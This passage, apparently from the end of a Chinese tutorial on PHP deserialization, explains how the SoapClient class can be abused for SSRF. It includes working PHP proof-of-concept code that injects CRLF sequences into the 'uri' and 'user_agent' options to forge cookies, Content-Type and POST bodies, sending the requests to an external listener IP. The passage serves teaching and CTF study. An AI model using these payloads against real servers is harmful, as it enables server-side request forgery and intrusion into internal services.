private ?string $_user_agent = null;
private bool $_keep_alive = true;
private ?int $_ssl_method = null;
private int $_soap_version;
private ?int $_use_proxy = null;
private array $_cookies = [];
private ?array $__default_headers = null;
private ?SoapFault $__soap_fault = null;
private ?string $__last_request = null;
private ?string $__last_response = null;
private ?string $__last_request_headers = null;
private ?string $__last_response_headers = null;
/* 方法 */
public __construct(?string $wsdl, array $options = [])
public __call(string $name, array $args): mixed
public __doRequest(
    string $request,
    string $location,
    string $action,
    int $version,
    bool $oneWay = false
): ?string
public __getCookies(): array
public __getFunctions(): ?array
public __getLastRequest(): ?string
public __getLastRequestHeaders(): ?string
public __getLastResponse(): ?string
public __getLastResponseHeaders(): ?string
public __getTypes(): ?array
public __setCookie(string $name, ?string $value = null): void
public __setLocation(?string $location = null): ?string
public __setSoapHeaders(SoapHeader|array|null $headers = null): bool
public __soapCall(
    string $name,
    array $args,
    ?array $options = null,
    SoapHeader|array|null $inputHeaders = null,
    array &$outputHeaders = null
): mixed
}
```

先从手册中看soap的构造方法，可以看到有两个参数，第一个参数`$wsdl`用来指明是否为wsdl模式，第二个参数`$options`是一个数组。
当在第一个参数中指明了wsdl模式后，第二个参数是可选的，可以没有；当第一个参数设置为非wsdl模式后，第二个参数中必须设置uri和location选项。location就是目标url，uri是soap服务的命令空间

![](./images/13.webp)

再看__call()方法，当调用类中不存在的方法时就会触发，当触发这个方法后，它就会向location中的目标URL发送一个soap请求

```php
<?php
$a = new SoapClient(null,array('uri'=>'aaa','location'=>'http://20.2.129.79:7777'));
$a->a();
```

在vps上监听对应的端口

![](./images/14.webp)

可以接收到一个post请求，并且`SOAPAction`的值明显是可控的，那么利用crlf我们就能控制数据包了

比如插入一个cookie

```php
<?php
$a = new SoapClient(null,array('uri'=>'aaa^^Cookie: test=123^^','location'=>'http://20.2.129.79:7777'));
$b = serialize($a);
$b = str_replace('^^',"\r\n",$b);

$c = unserialize($b);
$c->a();
?>
```

![](./images/15.webp)

但是对于POST数据包，还存在一个问题，即Content-Type的值，默认是text/xml，我们修改的SOAPAction在Content-Type的下面，无法控制Content-Type，也就不能控制POST的数据

在header里User-Agent在Content-Type前面，手册中也提到了如何设置User-Agent，我们可以在User-Agent中注入crlf，从而控制Content-Type的值

![](./images/16.webp)

```php
<?php
$post_data = "data=abc";
$a = new SoapClient(null,array('user_agent'=>'Mozilla/5.0^^Content-Type: application/x-www-form-urlencoded^^Content-Length: '.strlen($post_data).'^^^^'.$post_data,'uri'=>'aaa','location'=>'http://20.2.129.79:7777'));
$b = serialize($a);
$b = str_replace('^^',"\r\n",$b);

$c = unserialize($b);
$c->a();
//echo urlencode($b);
?>
```

还需要在结尾设置一个Content-Length，一方面对于post包是必须的，另一方面还能让多余的数据丢弃，不影响我们设定的值

![](./images/17.webp)

这样就能实现soapclient+crlf组合拳攻击ssrf了

---

参考文章:

- [由浅入深理解PHP反序列化漏洞 ↗](https://blog.csdn.net/mochu7777777/article/details/106909777)
- [[CTF]PHP反序列化总结 ↗](https://blog.csdn.net/solitudi/article/details/113588692)
- [PHP-反序列化（超细的） ↗](https://spaceman-911.gitee.io/2021/06/30/PHP-%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%EF%BC%88%E8%B6%85%E7%BB%86%E7%9A%84%EF%BC%89/)
